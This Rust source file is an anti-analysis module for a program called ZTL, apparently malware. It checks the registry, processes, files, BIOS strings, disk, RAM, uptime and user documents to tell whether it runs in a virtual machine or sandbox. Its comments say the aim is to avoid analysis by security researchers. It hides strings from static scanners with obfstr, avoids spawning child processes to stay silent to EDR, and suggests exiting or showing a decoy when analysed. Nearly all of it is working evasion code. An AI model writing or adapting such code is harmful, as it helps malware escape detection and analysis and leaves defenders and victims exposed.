//! Anti-VM Detection Module for ZTL
//!
//! This module detects if ZTL is running in a virtual machine or sandbox.
//! VMs and sandboxes are commonly used by security researchers to analyze malware.
//! By detecting these environments, ZTL can modify its behavior to avoid analysis.
//!
//! ## Detection Techniques:
//! 1. CPU Fan Detection - VMs don't have CPU fans (registry-based)
//! 2. Registry Artifacts - VMware/VirtualBox leave traces
//! 3. Process Detection - VM tools running (via snapshot, no wmic)
//! 4. Hardware Detection - VM-specific hardware IDs
//! 5. Disk/RAM/CPU checks via registry + WinAPI (no wmic)
//!
//! ## R&D v2 improvements:
//! - ZERO child process spawns (no wmic, no cmd, no powershell)
//! - All data gathered via registry reads + Windows API
//! - Completely silent to EDR process-chain monitoring
//!
//! ## Usage:
//! ```rust
//! use crate::stealth::anti_vm;
//! 
//! if anti_vm::is_virtual_machine() {
//!     // Exit or behave innocently
//! }
//! ```
//!
//! ## Reference:
//! Based on: https://github.com/Whitecat18/Rust-for-Malware-Development/tree/main/Evasion

#![cfg(target_os = "windows")]

use std::fs;
use log::{info, warn, debug};
use winreg::enums::*;
use winreg::RegKey;
use obfstr::obfstr;

/// VM detection result
#[derive(Debug, Clone)]
pub struct VmDetectionResult {
    /// Is this likely a VM?
    pub is_vm: bool,
    /// Confidence level (0-100)
    pub confidence: u8,
    /// Detection reasons
    pub reasons: Vec<String>,
    /// VM type if detected
    pub vm_type: Option<VmType>,
}

/// Known VM types
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum VmType {
    VMware,
    VirtualBox,
    HyperV,
    QEMU,
    Xen,
    Parallels,
    Sandbox,
    Unknown,
}

/// Returns VM MAC prefixes — generated at runtime via obfstr (invisible to static scanners)
fn vm_mac_prefixes() -> Vec<String> {
    vec![
        obfstr!("00:0C:29").to_string(),  // VMware
        obfstr!("00:50:56").to_string(),  // VMware
        obfstr!("08:00:27").to_string(),  // VirtualBox
        obfstr!("00:1C:14").to_string(),  // VMware
        obfstr!("00:15:5D").to_string(),  // Hyper-V
        obfstr!("52:54:00").to_string(),  // QEMU/KVM
    ]
}

/// Returns VM process names — runtime only, not in PE .rdata
fn vm_processes() -> Vec<String> {
    vec![
        obfstr!("vmtoolsd.exe").to_string(),
        obfstr!("vmwaretray.exe").to_string(),
        obfstr!("vmwareuser.exe").to_string(),
        obfstr!("vboxservice.exe").to_string(),
        obfstr!("vboxtray.exe").to_string(),
        obfstr!("xenservice.exe").to_string(),
        obfstr!("qemu-ga.exe").to_string(),
        obfstr!("vmsrvc.exe").to_string(),
        obfstr!("vmusrvc.exe").to_string(),
        obfstr!("prl_tools.exe").to_string(),
        obfstr!("prl_cc.exe").to_string(),
        obfstr!("sharedintapp.exe").to_string(),
        obfstr!("vmwareservice.exe").to_string(),
    ]
}

/// Returns VM registry keys — runtime only, not in PE .rdata
fn vm_registry_keys() -> Vec<(String, String)> {
    vec![
        (obfstr!("SOFTWARE\\VMware, Inc.\\VMware Tools").to_string(),                                        obfstr!("VMware").to_string()),
        (obfstr!("SOFTWARE\\Oracle\\VirtualBox Guest Additions").to_string(),                                 obfstr!("VirtualBox").to_string()),
        (obfstr!("SOFTWARE\\Microsoft\\Virtual Machine\\Guest\\Parameters").to_string(),                      obfstr!("Hyper-V").to_string()),
        (obfstr!("HARDWARE\\DEVICEMAP\\Scsi\\Scsi Port 0\\Scsi Bus 0\\Target Id 0\\Logical Unit Id 0").to_string(), obfstr!("Check Identifier").to_string()),
        (obfstr!("SYSTEM\\CurrentControlSet\\Services\\VBoxGuest").to_string(),                               obfstr!("VirtualBox").to_string()),
        (obfstr!("SYSTEM\\CurrentControlSet\\Services\\VBoxMouse").to_string(),                               obfstr!("VirtualBox").to_string()),
        (obfstr!("SYSTEM\\CurrentControlSet\\Services\\VBoxSF").to_string(),                                  obfstr!("VirtualBox").to_string()),
        (obfstr!("SYSTEM\\CurrentControlSet\\Services\\VBoxVideo").to_string(),                               obfstr!("VirtualBox").to_string()),
    ]
}

/// Returns VM file paths — runtime only, not in PE .rdata
fn vm_files() -> Vec<(String, String)> {
    vec![
        (obfstr!("C:\\Windows\\System32\\drivers\\vmmouse.sys").to_string(),  obfstr!("VMware").to_string()),
        (obfstr!("C:\\Windows\\System32\\drivers\\vmhgfs.sys").to_string(),   obfstr!("VMware").to_string()),
        (obfstr!("C:\\Windows\\System32\\drivers\\VBoxMouse.sys").to_string(), obfstr!("VirtualBox").to_string()),
        (obfstr!("C:\\Windows\\System32\\drivers\\VBoxGuest.sys").to_string(), obfstr!("VirtualBox").to_string()),
        (obfstr!("C:\\Windows\\System32\\drivers\\VBoxSF.sys").to_string(),    obfstr!("VirtualBox").to_string()),
        (obfstr!("C:\\Windows\\System32\\drivers\\VBoxVideo.sys").to_string(), obfstr!("VirtualBox").to_string()),
        (obfstr!("C:\\Windows\\System32\\vboxdisp.dll").to_string(),           obfstr!("VirtualBox").to_string()),
        (obfstr!("C:\\Windows\\System32\\vboxhook.dll").to_string(),           obfstr!("VirtualBox").to_string()),
        (obfstr!("C:\\Windows\\System32\\vboxogl.dll").to_string(),            obfstr!("VirtualBox").to_string()),
        (obfstr!("C:\\Windows\\System32\\Drivers\\Vmmouse.sys").to_string(),   obfstr!("VMware").to_string()),
    ]
}


// =============================================================================
// SILENT DETECTION FUNCTIONS — NO CHILD PROCESSES
// =============================================================================

/// Check for CPU fan via registry.
/// VMs don't have physical fans — if no cooling/thermal info, likely VM.
fn check_cpu_fan() -> (bool, String) {
    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    
    // Check SMBIOS cooling device data
    if hklm.open_subkey("HARDWARE\\DESCRIPTION\\System\\CoolingDevice").is_ok() {
        return (false, "Cooling device data present - likely bare metal".to_string());
    }
    
    // Check for ACPI thermal zones (physical machines have these)
    if hklm.open_subkey("SYSTEM\\CurrentControlSet\\Services\\ACPI\\Parameters").is_ok() {
        return (false, "ACPI thermal data present".to_string());
    }
    
    (true, "No cooling/thermal data - likely VM".to_string())
}

/// Check BIOS for VM signatures via registry (no wmic needed)
/// SMBIOS data is stored at HKLM\HARDWARE\DESCRIPTION\System\BIOS
fn check_bios_signature() -> (bool, Option<VmType>, String) {
    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    
    let bios_key = match hklm.open_subkey("HARDWARE\\DESCRIPTION\\System\\BIOS") {
        Ok(k) => k,
        Err(_) => return (false, None, "Could not read BIOS registry".to_string()),
    };
    
    // Read all relevant BIOS fields
    let mut bios_info = String::new();
    for field in &["SystemManufacturer", "SystemProductName", "BIOSVendor", 
                    "BIOSVersion", "BaseBoardManufacturer", "BaseBoardProduct"] {
        if let Ok(val) = bios_key.get_value::<String, _>(*field) {
            bios_info.push_str(&val.to_lowercase());
            bios_info.push(' ');
        }
    }
    
    if bios_info.contains("vmware") {
        (true, Some(VmType::VMware), "VMware signature in BIOS registry".to_string())
    } else if bios_info.contains("virtualbox") || bios_info.contains("vbox") {
        (true, Some(VmType::VirtualBox), "VirtualBox signature in BIOS registry".to_string())
    } else if bios_info.contains("hyper-v") || bios_info.contains("virtual machine") {
        (true, Some(VmType::HyperV), "Hyper-V signature in BIOS registry".to_string())
    } else if bios_info.contains("qemu") || bios_info.contains("bochs") {
        (true, Some(VmType::QEMU), "QEMU signature in BIOS registry".to_string())
    } else if bios_info.contains("xen") {
        (true, Some(VmType::Xen), "Xen signature in BIOS registry".to_string())
    } else if bios_info.contains("parallels") {
        (true, Some(VmType::Parallels), "Parallels signature in BIOS registry".to_string())
    } else {
        (false, None, "No VM signature in BIOS registry".to_string())
    }
}

/// Check for VM-related processes using CreateToolhelp32Snapshot (no wmic/cmd)
/// This is completely silent — direct Windows API, zero child processes.
fn check_vm_processes() -> (bool, Option<VmType>, Vec<String>) {
    use winapi::um::tlhelp32::*;
    use winapi::um::handleapi::CloseHandle;
    use winapi::shared::minwindef::FALSE;
    
    let mut found: Vec<String> = Vec::new();
    let mut vm_type: Option<VmType> = None;
    
    unsafe {
        let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snapshot == winapi::um::handleapi::INVALID_HANDLE_VALUE {
            return (false, None, found);
        }
        
        let mut entry: PROCESSENTRY32W = std::mem::zeroed();
        entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
        
        if Process32FirstW(snapshot, &mut entry) != FALSE as i32 {
            loop {
                let name_len = entry.szExeFile.iter()
                    .position(|&c| c == 0)
                    .unwrap_or(entry.szExeFile.len());
                let proc_name = String::from_utf16_lossy(&entry.szExeFile[..name_len])
                    .to_lowercase();
                
                for vm_proc in vm_processes().iter() {
                    if proc_name == vm_proc.to_lowercase() {
                        found.push(vm_proc.to_string());
                        
                        if vm_type.is_none() {
                            if proc_name.contains("vmware") {
                                vm_type = Some(VmType::VMware);
                            } else if proc_name.contains("vbox") {
                                vm_type = Some(VmType::VirtualBox);
                            } else if proc_name.contains("xen") {
                                vm_type = Some(VmType::Xen);
                            } else if proc_name.contains("qemu") {
                                vm_type = Some(VmType::QEMU);
                            } else if proc_name.contains("prl") {
                                vm_type = Some(VmType::Parallels);
                            }
                        }
                    }
                }
                
                if Process32NextW(snapshot, &mut entry) == FALSE as i32 {
                    break;
                }
            }
        }
        
        CloseHandle(snapshot);
    }
    
    (!found.is_empty(), vm_type, found)
}

/// Check for VM-related files
fn check_vm_files() -> (bool, Vec<String>) {
    let mut found: Vec<String> = Vec::new();

    for (path, vm_name) in vm_files().iter() {
        if fs::metadata(path).is_ok() {
            found.push(format!("{} ({})", path, vm_name));
        }
    }

    (!found.is_empty(), found)
}

/// Check VM registry artifacts (direct registry reads, no wmic)
fn check_vm_registry() -> (bool, Option<VmType>, Vec<String>) {
    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let mut found: Vec<String> = Vec::new();
    let mut vm_type: Option<VmType> = None;
    
    for (key_path, label) in vm_registry_keys().iter() {
        if hklm.open_subkey(key_path).is_ok() {
            found.push(format!("Registry: {} ({})", key_path, label));
            
            if vm_type.is_none() {
                if label.contains("VMware") {
                    vm_type = Some(VmType::VMware);
                } else if label.contains("VirtualBox") {
                    vm_type = Some(VmType::VirtualBox);
                } else if label.contains("Hyper-V") {
                    vm_type = Some(VmType::HyperV);
                }
            }
        }
    }
    
    (!found.is_empty(), vm_type, found)
}

/// Check disk size via GetDiskFreeSpaceExW (no wmic)
fn check_disk_size() -> (bool, String) {
    use winapi::um::fileapi::GetDiskFreeSpaceExW;
    use winapi::shared::minwindef::FALSE;
    
    let path: Vec<u16> = "C:\\\0".encode_utf16().collect();
    let mut total_bytes: u64 = 0;
    
    unsafe {
        let result = GetDiskFreeSpaceExW(
            path.as_ptr(),
            std::ptr::null_mut(),
            &mut total_bytes as *mut u64 as *mut _,
            std::ptr::null_mut(),
        );
        
        if result != FALSE as i32 {
            let gb = total_bytes / 1_000_000_000;
            if gb < 60 {
                return (true, format!("Small disk: {}GB (suspicious)", gb));
            } else {
                return (false, format!("Disk size: {}GB (normal)", gb));
            }
        }
    }
    
    (false, "Could not determine disk size".to_string())
}

/// Check RAM size via GlobalMemoryStatusEx (no wmic)
fn check_ram_size() -> (bool, String) {
    use winapi::um::sysinfoapi::{GlobalMemoryStatusEx, MEMORYSTATUSEX};
    
    unsafe {
        let mut mem_info: MEMORYSTATUSEX = std::mem::zeroed();
        mem_info.dwLength = std::mem::size_of::<MEMORYSTATUSEX>() as u32;
        
        if GlobalMemoryStatusEx(&mut mem_info) != 0 {
            let gb = mem_info.ullTotalPhys / 1_000_000_000;
            if gb < 4 {
                return (true, format!("Low RAM: {}GB (suspicious)", gb));
            } else {
                return (false, format!("RAM: {}GB (normal)", gb));
            }
        }
    }
    
    (false, "Could not determine RAM".to_string())
}

/// Check CPU count via GetSystemInfo (no wmic)
fn check_cpu_count() -> (bool, String) {
    use winapi::um::sysinfoapi::{GetSystemInfo, SYSTEM_INFO};
    
    unsafe {
        let mut sys_info: SYSTEM_INFO = std::mem::zeroed();
        GetSystemInfo(&mut sys_info);
        
        let cores = sys_info.dwNumberOfProcessors;
        if cores <= 2 {
            (true, format!("Only {} CPU cores (suspicious)", cores))
        } else {
            (false, format!("{} CPU cores (normal)", cores))
        }
    }
}

/// Real user apps that indicate bare metal (VMs/sandboxes don't have these)
const REAL_USER_APPS: [&str; 25] = [
    "discord.exe",
    "discord",
    "steam.exe",
    "steamwebhelper.exe",
    "spotify.exe",
    "chrome.exe",
    "firefox.exe",
    "brave.exe",
    "msedge.exe",
    "slack.exe",
    "teams.exe",
    "zoom.exe",
    "obs64.exe",
    "obs.exe",
    "vlc.exe",
    "whatsapp.exe",
    "telegram.exe",
    "signal.exe",
    "origin.exe",
    "epicgameslauncher.exe",
    "battle.net.exe",
    "upc.exe", // Ubisoft
    "gopherconnect.exe",
    "onedrive.exe",
    "dropbox.exe",
];

/// Check for real user applications using process snapshot (no wmic)
fn check_real_user_apps() -> (u8, Vec<String>) {
    use winapi::um::tlhelp32::*;
    use winapi::um::handleapi::CloseHandle;
    use winapi::shared::minwindef::FALSE;
    
    let mut found: Vec<String> = Vec::new();
    
    unsafe {
        let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snapshot == winapi::um::handleapi::INVALID_HANDLE_VALUE {
            return (0, found);
        }
        
        let mut entry: PROCESSENTRY32W = std::mem::zeroed();
        entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
        
        if Process32FirstW(snapshot, &mut entry) != FALSE as i32 {
            loop {
                let name_len = entry.szExeFile.iter()
                    .position(|&c| c == 0)
                    .unwrap_or(entry.szExeFile.len());
                let proc_name = String::from_utf16_lossy(&entry.szExeFile[..name_len])
                    .to_lowercase();
                
                for app in REAL_USER_APPS.iter() {
                    if proc_name == app.to_lowercase() {
                        found.push(app.to_string());
                    }
                }
                
                if Process32NextW(snapshot, &mut entry) == FALSE as i32 {
                    break;
                }
            }
        }
        
        CloseHandle(snapshot);
    }
    
    // More real apps = more likely bare metal
    let confidence_reduction = std::cmp::min(found.len() as u8 * 5, 25);
    (confidence_reduction, found)
}

/// Check system uptime via GetTickCount64 (no wmic)
fn check_system_uptime() -> (bool, String) {
    use winapi::um::sysinfoapi::GetTickCount64;
    
    unsafe {
        let uptime_ms = GetTickCount64();
        let uptime_minutes = uptime_ms / 60_000;
        
        if uptime_minutes < 10 {
            (true, format!("System uptime only {} minutes (suspicious - sandbox)", uptime_minutes))
        } else {
            (false, format!("System uptime: {} hours", uptime_minutes / 60))
        }
    }
}

/// Check for user documents (VMs are often clean)
fn check_user_documents() -> (u8, String) {
    let user_profile = std::env::var("USERPROFILE").unwrap_or_default();
    let documents = format!("{}\\Documents", user_profile);
    let downloads = format!("{}\\Downloads", user_profile);
    let desktop = format!("{}\\Desktop", user_profile);
    
    let mut file_count = 0;
    
    for dir in [documents, downloads, desktop].iter() {
        if let Ok(entries) = fs::read_dir(dir) {
            file_count += entries.count();
        }
    }
    
    if file_count < 5 {
        (10, format!("Only {} user files (suspicious - VM often clean)", file_count))
    } else if file_count < 20 {
        (0, format!("{} user files (somewhat normal)", file_count))
    } else {
        (0, format!("{} user files (normal user environment)", file_count))
    }
}


/// Main detection function - checks all VM indicators.
/// ZERO child processes spawned — completely silent to EDR.
pub fn detect_virtual_machine() -> VmDetectionResult {
    info!("[Anti-VM] Checking for virtual machine indicators...");
    
    let mut reasons: Vec<String> = Vec::new();
    let mut confidence: u8 = 0;
    let mut detected_vm_type: Option<VmType> = None;

    // Check CPU Fan via registry (weight: 30)
    let (no_fan, fan_msg) = check_cpu_fan();
    debug!("[Anti-VM] CPU Fan: {}", fan_msg);
    if no_fan {
        confidence += 30;
        reasons.push(fan_msg);
    }

    // Check BIOS via registry (weight: 25)
    let (bios_vm, bios_type, bios_msg) = check_bios_signature();
    debug!("[Anti-VM] BIOS: {}", bios_msg);
    if bios_vm {
        confidence += 25;
        reasons.push(bios_msg);
        if detected_vm_type.is_none() {
            detected_vm_type = bios_type;
        }
    }

    // Check VM registry artifacts (weight: 15)
    let (reg_found, reg_type, reg_items) = check_vm_registry();
    if reg_found {
        confidence += 15;
        reasons.push(format!("VM registry artifacts: {:?}", reg_items));
        if detected_vm_type.is_none() {
            detected_vm_type = reg_type;
        }
    }

    // Check VM processes via snapshot API (weight: 20)
    let (procs_found, proc_type, procs) = check_vm_processes();
    if procs_found {
        confidence += 20;
        reasons.push(format!("VM processes found: {:?}", procs));
        if detected_vm_type.is_none() {
            detected_vm_type = proc_type;
        }
    }

    // Check VM files (weight: 15)
    let (files_found, files) = check_vm_files();
    if files_found {
        confidence += 15;
        reasons.push(format!("VM files found: {:?}", files));
    }

    // Check disk size via API (weight: 5)
    let (small_disk, disk_msg) = check_disk_size();
    debug!("[Anti-VM] Disk: {}", disk_msg);
    if small_disk {
        confidence += 5;
        reasons.push(disk_msg);
    }

    // Check RAM via API (weight: 3)
    let (low_ram, ram_msg) = check_ram_size();
    debug!("[Anti-VM] RAM: {}", ram_msg);
    if low_ram {
        confidence += 3;
        reasons.push(ram_msg);
    }

    // Check CPU count via API (weight: 2)
    let (few_cpus, cpu_msg) = check_cpu_count();
    debug!("[Anti-VM] CPU: {}", cpu_msg);
    if few_cpus {
        confidence += 2;
        reasons.push(cpu_msg);
    }

    // Check system uptime via API (short = sandbox)
    let (short_uptime, uptime_msg) = check_system_uptime();
    debug!("[Anti-VM] Uptime: {}", uptime_msg);
    if short_uptime {
        confidence += 10;
        reasons.push(uptime_msg);
    }

    // Check for user documents (clean = suspicious)
    let (doc_addition, doc_msg) = check_user_documents();
    debug!("[Anti-VM] User docs: {}", doc_msg);
    if doc_addition > 0 {
        confidence += doc_addition;
        reasons.push(doc_msg);
    }

    // ===== REAL USER APP CHECK (REDUCES CONFIDENCE) =====
    let (app_reduction, real_apps) = check_real_user_apps();
    if !real_apps.is_empty() {
        info!("[Anti-VM] Real user apps detected: {:?}", real_apps);
        if confidence >= app_reduction {
            confidence -= app_reduction;
        } else {
            confidence = 0;
        }
        reasons.push(format!("Real user apps found (reduces VM likelihood): {:?}", real_apps));
    }

    // Cap confidence at 100
    if confidence > 100 {
        confidence = 100;
    }

    let is_vm = confidence >= 40;

    if is_vm {
        warn!("[Anti-VM] Virtual machine detected! Confidence: {}%", confidence);
        if let Some(ref vm) = detected_vm_type {
            warn!("[Anti-VM] VM Type: {:?}", vm);
        }
    } else {
        info!("[Anti-VM]  Appears to be running on bare metal (confidence: {}%)", 100 - confidence);
        if !real_apps.is_empty() {
            info!("[Anti-VM]  User apps like {:?} indicate real PC", 
                real_apps.iter().take(3).collect::<Vec<_>>());
        }
    }

    VmDetectionResult {
        is_vm,
        confidence,
        reasons,
        vm_type: detected_vm_type,
    }
}


/// Quick check - just returns true/false
pub fn is_virtual_machine() -> bool {
    detect_virtual_machine().is_vm
}

/// Initialize Anti-VM detection and return result
pub fn init() -> VmDetectionResult {
    let result = detect_virtual_machine();
    
    if result.is_vm {
        warn!(" [Anti-VM] Running in VM/Sandbox - modifying behavior");
    } else {
        info!(" [Anti-VM] Bare metal detected - normal operation");
    }
    
    result
}

/// Get evasion recommendations based on VM detection
pub fn get_evasion_recommendation(result: &VmDetectionResult) -> &'static str {
    if !result.is_vm {
        "Normal operation"
    } else if result.confidence >= 80 {
        "Exit immediately or show decoy application"
    } else if result.confidence >= 60 {
        "Delay execution and reduce suspicious activity"
    } else {
        "Proceed with caution, reduce API calls"
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_vm_type_enum() {
        assert_eq!(VmType::VMware, VmType::VMware);
        assert_ne!(VmType::VMware, VmType::VirtualBox);
    }

    #[test]
    fn test_vm_detection_result() {
        let result = VmDetectionResult {
            is_vm: false,
            confidence: 0,
            reasons: vec![],
            vm_type: None,
        };
        assert!(!result.is_vm);
    }
}
